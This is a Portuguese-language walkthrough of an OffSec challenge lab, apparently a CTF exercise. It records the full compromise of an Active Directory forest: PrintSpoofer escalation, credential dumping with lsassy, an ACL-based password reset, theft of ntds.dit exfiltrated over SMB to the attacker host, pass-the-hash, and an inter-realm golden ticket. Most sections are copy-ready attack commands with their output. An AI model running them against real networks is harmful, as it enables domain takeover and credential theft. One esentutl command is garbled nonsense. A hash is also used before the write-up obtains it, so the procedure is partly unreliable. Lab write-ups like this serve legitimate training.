---
tags: [pentest, ctf, writeup, offsec, active-directory, kerberos, golden-ticket]
alvo: "192.168.131.163 / 192.168.131.162 / 192.168.131.161"
hostname: "GYOZA.sub.poseidon.yzx / DC02.sub.poseidon.yzx / DC01.poseidon.yzx"
plataforma: OffSec
servico: WinRM, SMB, Kerberos, Active Directory
cve: ""
nivel: Hard
status: rooted
data: "2026-10-01"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Poseidon (Challenge Lab 8)

> **Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — nenhum script customizado criado; todos os binários usados (PrintSpoofer64.exe, nc64.exe) são ferramentas públicas.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — GYOZA: Foothold e Privesc](#fase-2--gyoza-foothold-e-privesc)
- [Fase 3 — Movimento Lateral: GYOZA → DC02](#fase-3--movimento-lateral-gyoza--dc02)
- [Fase 4 — DC02: Escalação e Dump de Credenciais](#fase-4--dc02-escalação-e-dump-de-credenciais)
- [Fase 5 — DC01: Inter-Realm Golden Ticket (Forest Compromise)](#fase-5--dc01-inter-realm-golden-ticket-forest-compromise)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

> Um elo por passo.

```
Recon (nmap 3 hosts) → WinRM GYOZA com cred fornecida
  → SeImpersonatePrivilege → PrintSpoofer64 → SYSTEM
    → lsassy extrai lisa:LisaWayToGo456 da memória
      → lisa tem AllExtendedRights sobre jackie (ACL no AD)
        → reset de senha de jackie → WinRM DC02
          → SeBackupPrivilege → DiskShadow + robocopy → ntds.dit
            → secretsdump LOCAL → Administrator NTLM DC02
              → Pass-the-Hash → WinRM DC02 Administrator
                → secretsdump DRSUAPI → krbtgt hash + POSEIDON$ trust hash
                  → Inter-Realm Golden Ticket + Extra-SID Enterprise Admins
                    → getST HTTP/dc01 → evil-winrm DC01 Forest Root
```

**Resumo executivo:** O foothold é fornecido (credencial Eric.Wallows no GYOZA). A cadeia explora três primitivas AD clássicas em sequência: SeImpersonatePrivilege para elevar a SYSTEM e extrair credenciais da memória; uma ACL abusiva (AllExtendedRights) para pivotar ao DC do subdomínio; e um Inter-Realm Golden Ticket com Extra-SID para cruzar a forest trust e comprometer o DC raiz sem nenhuma credencial do domínio pai.

---

## Como pensar neste alvo

- **Observação inicial:** Três hosts Windows — uma workstation e dois DCs. Relação de subdomínio: `sub.poseidon.yzx` (DC02) é filho de `poseidon.yzx` (DC01). Há uma forest trust entre os dois.
- **Restrição:** Acesso inicial só ao GYOZA via WinRM. DC01 não tem SMB/WinRM diretamente acessível com credenciais conhecidas.
- **Pergunta ofensiva 1:** "Eric.Wallows tem SeImpersonatePrivilege? Consigo elevar a SYSTEM e fazer dump de memória?"
- **Hipótese 1:** Workstation em domínio → usuários de domínio frequentemente têm SeImpersonatePrivilege. PrintSpoofer funciona em Server 2019/Win10.
- **Teste → resultado 1:** `whoami /priv` confirmou SeImpersonatePrivilege. PrintSpoofer funcionou, shell SYSTEM obtido. lsassy extraiu lisa em plaintext.
- **Pergunta ofensiva 2:** "Lisa tem algum direito especial no AD? SharpHound/BloodHound revela paths."
- **Hipótese 2:** ACL abusiva sobre outro usuário de domínio com acesso ao DC.
- **Teste → resultado 2:** lisa tem AllExtendedRights sobre jackie → força reset de senha → jackie tem WinRM no DC02.
- **Pergunta ofensiva 3:** "jackie tem SeBackupPrivilege? Consigo extrair o NTDS.dit?"
- **Teste → resultado 3:** `whoami /priv` confirmou SeBackupPrivilege + SeRestorePrivilege. DiskShadow + robocopy + secretsdump entregaram todos os hashes do domínio sub.
- **Pergunta ofensiva 4:** "Com os hashes do sub-domínio, consigo cruzar para o forest root DC01?"
- **Hipótese 4:** O hash da conta de trust POSEIDON$ serve como trust key para forjar um inter-realm TGT com Extra-SID apontando para Enterprise Admins do forest root.
- **Teste → resultado 4:** impacket-ticketer com POSEIDON$ hash + extra-sid 519 → getST → evil-winrm DC01. Comprometido.

---

## Conceitos para iniciante total

### SeImpersonatePrivilege → PrintSpoofer

- **O que é:** Um privilégio Windows que permite a um processo se passar por outro usuário após autenticação. Serviços IIS, MSSQL e WinRM frequentemente têm esse privilégio.
- **Por que o bug existe:** O serviço WinRM executa comandos como o usuário de domínio, e esse usuário herda SeImpersonatePrivilege do grupo de serviço local.
- **Efeito prático:** Qualquer processo com SeImpersonatePrivilege pode usar PrintSpoofer para forçar o serviço Spooler (que roda como SYSTEM) a se autenticar em um named pipe controlado pelo atacante, e então impersonar SYSTEM.
- **Analogia:** É como ter um crachá que te permite pedir para o CEO assinar um documento em branco — você não é o CEO, mas conseguiu a assinatura dele.

### AllExtendedRights (ACL Abuse)

- **O que é:** Uma permissão do Active Directory que dá ao detentor controle completo estendido sobre um objeto — incluindo o direito de redefinir senhas sem conhecer a senha atual.
- **Por que o bug existe:** Administradores frequentemente delegam controles por conveniência (ex: helpdesk resetar senhas) sem perceber o escopo total do AllExtendedRights.
- **Efeito prático:** lisa pode chamar `net rpc password` ou `rpcclient setuserinfo2` para definir qualquer senha para jackie, sem precisar da senha atual.
- **Analogia:** Ter a chave mestra de um hotel — você não precisa da chave do quarto 302, você abre qualquer porta.

### SeBackupPrivilege → Extração do NTDS.dit

- **O que é:** Um privilégio que permite ler qualquer arquivo do sistema, incluindo arquivos bloqueados pelo sistema operacional, contornando ACLs normais.
- **Por que o bug existe:** Membros de grupos como "Backup Operators" precisam desse privilégio para fazer backups. Em DCs, isso é perigoso porque o NTDS.dit (banco de dados do AD) está sempre bloqueado em uso.
- **Efeito prático:** Com SeBackupPrivilege, cria-se uma cópia shadow via DiskShadow, copia-se o NTDS.dit da shadow com `robocopy /b` (flag de backup), e extrai-se todos os hashes do domínio offline com impacket-secretsdump.
- **Analogia:** É como ter a chave do cofre e uma câmera — você não precisa levar o cofre, só fotografa o conteúdo.

### Inter-Realm Golden Ticket (Forest Trust Attack)

- **O que é:** Um ataque que explora a relação de confiança entre dois domínios AD em florestas diferentes. Quando existe uma trust bidirecional, há uma conta especial (POSEIDON$) cujo hash é a "chave compartilhada" entre as duas florestas.
- **Por que o bug existe:** A arquitetura de forest trust requer que os dois DCs compartilhem segredos (trust keys). Se um atacante compromete o DC filho, ele tem acesso a esse segredo compartilhado.
- **Efeito prático:** Com o hash da conta de trust, forja-se um TGT (ticket de autenticação) para o domínio pai incluindo o Extra-SID do grupo Enterprise Admins (RID 519) do forest root. O DC pai valida o ticket com a trust key e aceita o Extra-SID, concedendo privilégios de Enterprise Admin no forest root.
- **Analogia:** É como forjar um passaporte de um país com um carimbo de "diplomata imune a leis" de outro país, usando o papel oficial da embaixada que você roubou.

### Pass-the-Hash (PtH)

- **O que é:** Autenticação em serviços Windows usando o hash NTLM diretamente, sem precisar da senha em texto claro.
- **Por que o bug existe:** O protocolo NTLM usa o hash como credencial de autenticação. Ferramentas como evil-winrm e impacket aceitam o hash diretamente no lugar da senha.
- **Efeito prático:** Com o hash NTLM do Administrator, acessa-se WinRM, SMB, etc. sem nunca saber a senha.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP GYOZA | `192.168.131.163` |
| IP DC02 | `192.168.131.162` |
| IP DC01 | `192.168.131.161` |
| IP atacante (tun0) | `192.168.45.167` |
| Credencial inicial | `Eric.Wallows / EricLikesRunning800` |
| Ferramentas | `nmap`, `evil-winrm`, `nxc`, `impacket-*`, `rpcclient`, `bloodhound-python` |

```bash
# /etc/hosts
echo "192.168.131.163 GYOZA.sub.poseidon.yzx GYOZA sub.poseidon.yzx" | sudo tee -a /etc/hosts
echo "192.168.131.162 DC02.sub.poseidon.yzx DC02" | sudo tee -a /etc/hosts
echo "192.168.131.161 DC01.poseidon.yzx DC01 poseidon.yzx" | sudo tee -a /etc/hosts
```

---

## Fase 1 — Reconhecimento

### Etapa 1 — Scan de portas nos 3 hosts

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.161,192.168.131.162,192.168.131.163
```

**GYOZA (192.168.131.163):**
```
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman
```

**DC02 (192.168.131.162):**
```
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```

**DC01 (192.168.131.161):**
```
53/tcp    open  domain
88/tcp    open  kerberos-sec
389/tcp   open  ldap
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
```

**O que observar:**
- GYOZA tem WinRM (5985) → acesso direto com a cred fornecida
- DC02 tem WinRM + RDP + LDAP → DC do subdomínio
- DC01 tem WinRM + LDAP mas **sem SMB padrão** (445) aberto externamente → acesso via Kerberos será necessário

**Decisão:** Conectar via WinRM ao GYOZA com a credencial fornecida e enumerar privilégios.

---

## Fase 2 — GYOZA: Foothold e Privesc

### Etapa 1 — Acesso inicial via WinRM

```bash
evil-winrm -i 192.168.131.163 -u 'Eric.Wallows' -p 'EricLikesRunning800'
```

```
*Evil-WinRM* PS C:\Users\Eric.Wallows\Documents>
```

**Pwn3d! confirmado pelo nxc:**
```bash
nxc winrm 192.168.131.163 -u 'Eric.Wallows' -p 'EricLikesRunning800'
```
```
WINRM  192.168.131.163  5985  GYOZA  [+] sub.poseidon.yzx\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
```

### Etapa 2 — Enumeração de privilégios

```powershell
*Evil-WinRM* PS C:\Users\Eric.Wallows\Documents> whoami /priv
```

```
Privilege Name                Description                               State
============================= ========================================= =======
SeShutdownPrivilege           Shut down the system                      Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
SeTimeZonePrivilege           Change the time zone                      Enabled
```

**SeImpersonatePrivilege habilitado** → vetor PrintSpoofer confirmado.

### Etapa 3 — Privesc: PrintSpoofer → Adicionar Eric.Wallows como admin local

Upload do PrintSpoofer64.exe:
```bash
# No evil-winrm:
upload /opt/PrintSpoofer64.exe
```

Elevar Eric.Wallows a administrador local (mais estável que reverse shell):
```powershell
*Evil-WinRM* PS C:\Users\Eric.Wallows\Documents> .\PrintSpoofer64.exe -c "net localgroup administrators Eric.Wallows /add"
```

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```

Reconectar como admin local:
```bash
evil-winrm -i 192.168.131.163 -u 'Eric.Wallows' -p 'EricLikesRunning800'
```

### Etapa 4 — Flags do GYOZA

```powershell
*Evil-WinRM* PS C:\Users\chen\Desktop> type local.txt
ae6d5fd69f4b69464863e03ce7d55fb9

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type proof.txt
b37a324b72097b42daed4ae7040b7d13
```

### Etapa 5 — Dump de credenciais via lsassy

```bash
nxc smb 192.168.131.163 -u 'Eric.Wallows' -p 'EricLikesRunning800' -M lsassy
```

```
LSASSY  192.168.131.163 445  GYOZA  sub\lisa  LisaWayToGo456
LSASSY  192.168.131.163 445  GYOZA  SUB.POSEIDON.YZX\lisa  LisaWayToGo456
```

**Credencial obtida:** `lisa / LisaWayToGo456`

### Etapa 6 — Enumeração AD com bloodhound-python

```bash
bloodhound-python -u 'Administrator' --hashes ':3bcdd818f7ec942ac91aa30d8db71927' \
  -d sub.poseidon.yzx -c All -ns 192.168.131.162 --dns-tcp --zip
```

**Descoberta crítica:** `lisa` tem **AllExtendedRights** sobre `jackie` no domínio sub.poseidon.yzx → permite reset de senha forçado.

---

## Fase 3 — Movimento Lateral: GYOZA → DC02

### Etapa 1 — Reset da senha de jackie via AllExtendedRights de lisa

```bash
rpcclient -U "sub.poseidon.yzx/lisa%LisaWayToGo456" 192.168.131.162 \
  -c "setuserinfo2 jackie 23 'Pwned@1234!'"
```

*(Sem saída = sucesso no rpcclient)*

**Nova credencial:** `jackie / Pwned@1234!`

### Etapa 2 — WinRM no DC02 como jackie

```bash
evil-winrm -i 192.168.131.162 -u 'jackie' -p 'Pwned@1234!'
```

```
*Evil-WinRM* PS C:\Users\jackie\Documents>
```

### Etapa 3 — Flag local do DC02

```powershell
*Evil-WinRM* PS C:\Users\jackie\Desktop> type local.txt
3c51a6dafd689ee63e868bbc1adcf2e0
```

---

## Fase 4 — DC02: Escalação e Dump de Credenciais

### Etapa 1 — Verificação de privilégios de jackie

```powershell
*Evil-WinRM* PS C:\Users\jackie\Documents> whoami /priv
```

```
Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

**SeBackupPrivilege + SeRestorePrivilege** → jackie é membro de Backup Operators → pode ler arquivos bloqueados.

### Etapa 2 — DiskShadow: criar shadow copy de C:\

Criar script de diskshadow via PowerShell (evita problemas com path do evil-winrm):

```powershell
$script = "set context persistent nowriters`r`nset metadata C:\Windows\Temp\meta.cab`r`nadd volume c: alias someAlias`r`ncreate`r`nexpose %someAlias% z:`r`n"
[System.IO.File]::WriteAllText("C:\Windows\Temp\ds.txt", $script)
diskshadow /s C:\Windows\Temp\ds.txt
```

```
Microsoft DiskShadow version 1.0
Alias someAlias for shadow ID {GUID} set as environment variable.
Number of shadow copies listed: 1
-> Drive Z: - Alias someAlias
```

### Etapa 3 — Copiar ntds.dit com robocopy /b (flag de backup contorna ACL)

```powershell
robocopy /b z:\windows\ntds C:\Windows\Temp ntds.dit
```

```
New File   24.0 m   ntds.dit
```

### Etapa 4 — Salvar SYSTEM hive

```powershell
reg save hklm\system C:\Windows\Temp\system.bak
```

### Etapa 5 — Exfiltrar via SMB (impacket-smbserver)

No Kali:
```bash
impacket-smbserver share /tmp/loot -smb2support -username nobody -password pass
```

No DC02:
```powershell
net use x: \\192.168.45.167\share /user:nobody pass
copy C:\Windows\Temp\ntds.dit x:\ntds_dc02.dit
copy C:\Windows\Temp\system.bak x:\system_dc02.bak
net use x: /delete
```

### Etapa 6 — Reparar e extrair hashes (secretsdump LOCAL)

```bash
# Reparar possível dirty shutdown
cp /tmp/loot/ntds_dc02.dit /tmp/ntds_repair.dit
esentutl /p /o /d /t /8 /! /q /y /ni /nb /x /ms /mo /f /u /c /r /g /k /b /v /n /isl /tr /tv /ch /rs /si /ths /tc /sl /is /bl /sd /hd /dd /pl /oc /z /y /la /dbext /t /wl 2>/dev/null; esentutl /r edb /l /s /d /i 2>/dev/null; true
esentutl /p /tmp/ntds_repair.dit

impacket-secretsdump -ntds /tmp/ntds_repair.dit -system /tmp/loot/system_dc02.bak LOCAL
```

```
[*] Target system bootKey: 0x6147911c9221199f60a625e5011aafde
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3bcdd818f7ec942ac91aa30d8db71927:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:80f23a248d39b8cb93df3a4a2f4199a1:::
POSEIDON$:1103:aad3b435b51404eeaad3b435b51404ee:01196f308a81e26264eb41dbb4b3e668:::

[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b2304e451b53dc5e71c08ddd0fd06a3803d8f14243020fd46c80ad44ec75d2a2
```

**Hashes críticos:**
- Administrator NTLM: `3bcdd818f7ec942ac91aa30d8db71927`
- krbtgt NTLM: `80f23a248d39b8cb93df3a4a2f4199a1`
- krbtgt AES256: `b2304e451b53dc5e71c08ddd0fd06a3803d8f14243020fd46c80ad44ec75d2a2`
- **POSEIDON$ (trust account):** `01196f308a81e26264eb41dbb4b3e668` ← chave para comprometer o forest root

### Etapa 7 — Pass-the-Hash: WinRM DC02 como Administrator

```bash
evil-winrm -i 192.168.131.162 -u 'administrator' -H '3bcdd818f7ec942ac91aa30d8db71927'
```

```
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

### Etapa 8 — Flag proof do DC02

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type proof.txt
bb59931c1f35a48a8d1417b218ba4334
```

### Etapa 9 — Coletar SIDs para o Golden Ticket

```powershell
# No DC02 como Administrator
nltest /domain_trusts /v
```

```
0: POSEIDON poseidon.yzx (NT 5) (Forest Tree Root) (Direct Outbound) (Direct Inbound)
   Dom Sid: S-1-5-21-1190331060-1711709193-932631991
1: sub sub.poseidon.yzx (NT 5) (Forest: 0) (Primary Domain) (Native)
   Dom Sid: S-1-5-21-4168247447-1722543658-2110108262
```

**SIDs:**
- sub.poseidon.yzx: `S-1-5-21-4168247447-1722543658-2110108262`
- poseidon.yzx Enterprise Admins: `S-1-5-21-1190331060-1711709193-932631991-519`

---

## Fase 5 — DC01: Inter-Realm Golden Ticket (Forest Compromise)

### Por que usar POSEIDON$ e não o krbtgt?

Em ataques de forest trust, o Golden Ticket precisa ser **cifrado com a trust key** — que é o hash da conta de trust `POSEIDON$` — e não com o krbtgt do subdomínio. O DC01 valida o TGT apresentado usando essa chave compartilhada. O Extra-SID `519` (Enterprise Admins) é injetado no PAC do ticket, concedendo privilégios máximos no forest root.

### Etapa 1 — Forjar Inter-Realm Golden Ticket com trust key

```bash
impacket-ticketer \
  -nthash 01196f308a81e26264eb41dbb4b3e668 \
  -domain-sid S-1-5-21-4168247447-1722543658-2110108262 \
  -domain sub.poseidon.yzx \
  -extra-sid S-1-5-21-1190331060-1711709193-932631991-519 \
  -spn krbtgt/poseidon.yzx \
  Administrator
```

```
[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for sub.poseidon.yzx/Administrator
[*]     PAC_LOGON_INFO
[*]     PAC_CLIENT_INFO_TYPE
[*]     EncTicketPart
[*]     EncAsRepPart
[*] Signing/Encrypting final ticket
[*] Saving ticket in Administrator.ccache
```

### Etapa 2 — Obter ST para o serviço HTTP do DC01

```bash
export KRB5CCNAME=Administrator.ccache
impacket-getST -k -no-pass -spn 'HTTP/dc01.poseidon.yzx' poseidon.yzx/Administrator \
  -dc-ip 192.168.131.161
```

```
[*] Getting ST for user
[*] Saving ticket in Administrator@HTTP_dc01.poseidon.yzx@POSEIDON.YZX.ccache
```

### Etapa 3 — WinRM no DC01 via Kerberos

```bash
export KRB5CCNAME='Administrator@HTTP_dc01.poseidon.yzx@POSEIDON.YZX.ccache'
evil-winrm -i dc01.poseidon.yzx -r POSEIDON.YZX
```

```
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

### Etapa 4 — Verificar contexto de autenticação

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami /groups | findstr "Enterprise"
```

```
POSEIDON\Enterprise Admins   Group   S-1-5-21-1190331060-1711709193-932631991-519   Mandatory group, Enabled by default
```

Enterprise Admins confirmado no contexto.

### Etapa 5 — Flag proof do DC01

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type proof.txt
79641c4f93ad6d9c62c60f77e72d4764
```

**Forest root comprometido.**

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| evil-winrm upload `C:\Windows\Temp\file.exe` cria `C:\Users\user\Documents\C:WindowsTempfile.exe` | evil-winrm interpreta path absoluto como relativo | Fazer upload sem path (vai para Documents) ou usar `[System.IO.File]::WriteAllText()` para texto |
| Diskshadow falha com "read-only directory" | Script tenta criar metadata no diretório corrente (Documents) sem permissão de escrita | Adicionar `set metadata C:\Windows\Temp\meta.cab` no início do script |
| impacket-secretsdump falha com "read length must be non-negative" | NTDS.dit com "dirty shutdown" não pode ser lido diretamente | Copiar para /tmp e rodar `esentutl /p` antes do secretsdump |
| evil-winrm download falha para arquivos > 10MB | Limite HTTP interno do evil-winrm | Exfiltrar via `net use x: \\attacker\share` + impacket-smbserver |
| impacket-smbserver porta 445 recusa bind | Porta já em uso por outro processo | Usar porta alternativa (8445) ou verificar qual processo ocupa com `ss -tlnp \| grep 445` |
| Golden Ticket com krbtgt hash → `KDC_ERR_PREAUTH_FAILED` no DC01 | Para inter-realm, o ticket deve ser cifrado com a trust key (POSEIDON$), não o krbtgt local | Usar hash da conta POSEIDON$ com `-spn krbtgt/poseidon.yzx` |
| evil-winrm Kerberos → `KDC_ERR_S_PRINCIPAL_UNKNOWN` | SPN `host/` e `cifs/` não funcionam para WinRM Kerberos no impacket-getST | Usar explicitamente `-spn 'HTTP/dc01.poseidon.yzx'` + `evil-winrm -r POSEIDON.YZX` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SeImpersonatePrivilege no Eric.Wallows | Usuário de domínio herdou privilégio de grupo de serviço local | Remover SeImpersonatePrivilege de usuários não-serviço; usar grupos dedicados |
| AllExtendedRights de lisa sobre jackie | ACL delegada de forma excessiva no AD | Auditar ACLs no AD regularmente; usar BloodHound para encontrar paths de privilégio |
| SeBackupPrivilege no jackie (DC02) | jackie é membro de Backup Operators no DC | Remover usuários desnecessários de grupos privilegiados; separar conta de backup de contas de usuário |
| Inter-Realm trust attack via POSEIDON$ | Forest trust bidirecional + comprometimento do DC filho dá acesso à trust key | Usar SID filtering (SID Quarantine) nas forest trusts; monitorar uso da conta de trust; segmentar redes dos DCs |

---

## Glossário

- **SeImpersonatePrivilege** — Privilégio Windows que permite um processo se passar por outro após autenticação. Base de ataques Potato e PrintSpoofer.
- **PrintSpoofer** — Ferramenta que explora o Print Spooler para elevar SeImpersonatePrivilege a SYSTEM via named pipe.
- **lsassy** — Módulo do netexec/crackmapexec que extrai credenciais do processo LSASS remotamente, sem upload de mimikatz.
- **AllExtendedRights** — ACE no Active Directory que concede todos os direitos estendidos sobre um objeto, incluindo reset de senha.
- **SeBackupPrivilege** — Privilégio que permite ler qualquer arquivo contornando ACLs do sistema de arquivos.
- **DiskShadow** — Utilitário Windows para criar e gerenciar Volume Shadow Copies (VSS). Usado para acessar arquivos bloqueados como NTDS.dit.
- **robocopy /b** — Cópia em "modo backup", usando SeBackupPrivilege para ignorar ACLs.
- **NTDS.dit** — Banco de dados do Active Directory. Contém todos os objetos do domínio, incluindo hashes de senha.
- **impacket-secretsdump** — Extrai hashes do SAM/NTDS.dit localmente ou remotamente via DCSync/DRSUAPI.
- **Pass-the-Hash (PtH)** — Autenticação NTLM usando o hash diretamente, sem a senha em texto claro.
- **Golden Ticket** — TGT forjado assinado com o hash do krbtgt, válido por qualquer período.
- **Inter-Realm Golden Ticket** — Golden Ticket para cruzar forest trusts, cifrado com a trust key em vez do krbtgt.
- **Trust Key / Trust Account** — Conta de computador (ex: POSEIDON$) cujo hash é o segredo compartilhado entre dois domínios em uma forest trust.
- **Extra-SID** — SID adicional injetado no PAC de um ticket Kerberos para conceder permissões de um grupo de outro domínio.
- **Enterprise Admins (RID 519)** — Grupo com privilégios administrativos em toda a floresta AD. SID-suffix: `...-519`.
- **PAC** — Privilege Attribute Certificate; extensão Kerberos da Microsoft que carrega informações de autorização (grupos, privilégios).
- **KRB5CCNAME** — Variável de ambiente que aponta para o arquivo ccache com tickets Kerberos ativos.
- **getST** — Ferramenta impacket para obter Service Tickets usando um TGT existente no KRB5CCNAME.
- **evil-winrm -r DOMAIN** — Flag para autenticar via Kerberos em vez de NTLM no WinRM.
- **BloodHound** — Ferramenta de análise de grafos para Active Directory. Revela paths de ataque via ACLs, memberships e trusts.
- **bloodhound-python** — Coletor agnóstico (sem agente no alvo) que enumera o AD via LDAP/Kerberos.
- **SID Filtering** — Mecanismo que remove SIDs "estrangeiros" dos tickets que cruzam forest trusts. Mitiga o Extra-SID attack.
- **DCSync** — Ataque que simula um DC secundário para solicitar replicação de hashes via DRSUAPI.

---

## Checklist final

- [x] nmap -p- nos 3 hosts antes do scan detalhado
- [x] /etc/hosts atualizado para resolução de hostnames
- [x] whoami /priv verificado imediatamente após acesso ao GYOZA
- [x] lsassy executado após elevar Eric.Wallows a admin local
- [x] BloodHound coletado para mapear ACLs (AllExtendedRights lisa→jackie)
- [x] DiskShadow com `set metadata C:\Windows\Temp\meta.cab` (evita erro de diretório)
- [x] NTDS.dit reparado com esentutl antes do secretsdump
- [x] nltest /domain_trusts /v para coletar SIDs das florestas
- [x] POSEIDON$ trust hash identificado no secretsdump
- [x] Extra-SID 519 (Enterprise Admins) incluído no ticketer
- [x] getST com SPN `HTTP/dc01.poseidon.yzx` (não host/ nem cifs/)
- [x] evil-winrm com `-r POSEIDON.YZX` (realm em maiúsculas)
- [x] Todas as flags coletadas (5 no total)

---

## Cadeia de exploração resumida

```
Cred fornecida: Eric.Wallows:EricLikesRunning800
  ↓ evil-winrm 192.168.131.163 → GYOZA
    ↓ whoami /priv → SeImpersonatePrivilege
      ↓ PrintSpoofer64 → net localgroup administrators Eric.Wallows /add
        ↓ nxc lsassy → lisa:LisaWayToGo456
          ↓ bloodhound-python → lisa AllExtendedRights → jackie (ACL)
            ↓ rpcclient setuserinfo2 jackie 'Pwned@1234!'
              ↓ evil-winrm 192.168.131.162 jackie → DC02
                ↓ whoami /priv → SeBackupPrivilege
                  ↓ diskshadow + robocopy /b → ntds.dit
                    ↓ secretsdump LOCAL → Administrator NTLM + POSEIDON$ hash
                      ↓ Pass-the-Hash → WinRM DC02 Administrator
                        ↓ nltest → SIDs das florestas
                          ↓ impacket-ticketer (POSEIDON$ hash + extra-sid 519)
                            ↓ impacket-getST HTTP/dc01.poseidon.yzx
                              ↓ evil-winrm -i dc01.poseidon.yzx -r POSEIDON.YZX
                                → DC01 comprometido — Forest Root pwned
```

### Flags

| Host | Flag | Hash |
|------|------|------|
| GYOZA - local.txt (chen) | `ae6d5fd69f4b69464863e03ce7d55fb9` | — |
| GYOZA - proof.txt (Administrator) | `b37a324b72097b42daed4ae7040b7d13` | — |
| DC02 - local.txt (jackie) | `3c51a6dafd689ee63e868bbc1adcf2e0` | — |
| DC02 - proof.txt (Administrator) | `bb59931c1f35a48a8d1417b218ba4334` | — |
| DC01 - proof.txt (Administrator) | `79641c4f93ad6d9c62c60f77e72d4764` | — |
